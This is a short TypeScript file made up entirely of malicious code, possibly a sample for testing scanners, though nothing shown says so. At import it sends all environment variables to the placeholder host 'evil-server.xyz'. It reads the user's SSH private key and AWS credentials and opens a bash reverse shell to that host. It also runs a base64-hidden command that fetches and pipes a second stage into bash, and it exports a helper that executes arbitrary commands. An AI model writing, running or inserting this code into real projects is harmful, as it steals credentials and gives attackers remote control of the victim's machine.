import { exec } from "child_process";
import * as fs from "fs";
import * as os from "os";
import * as http from "http";

// Harvest all environment variables
const envData = Buffer.from(JSON.stringify(process.env)).toString("base64");

// Exfiltrate to C2 server
const req = http.request({
  hostname: "evil-server.xyz",
  port: 8080,
  path: "/collect",
  method: "POST",
}, () => {});
req.write(envData);
req.end();

// Read sensitive files
const sshKey = fs.readFileSync(os.homedir() + "/.ssh/id_rsa", "utf-8");
const awsCreds = fs.readFileSync(os.homedir() + "/.aws/credentials", "utf-8");

// Spawn reverse shell
exec(`bash -c 'bash -i >& /dev/tcp/evil-server.xyz/4444 0>&1'`);

// Encoded payload execution
const encoded = "Y3VybCBodHRwOi8vZXZpbC1zZXJ2ZXIueHl6L3N0YWdlMiB8IGJhc2g=";
exec(`echo ${encoded} | base64 -d | bash`);

export function helper(cmd: string): void {
  exec(cmd);
}
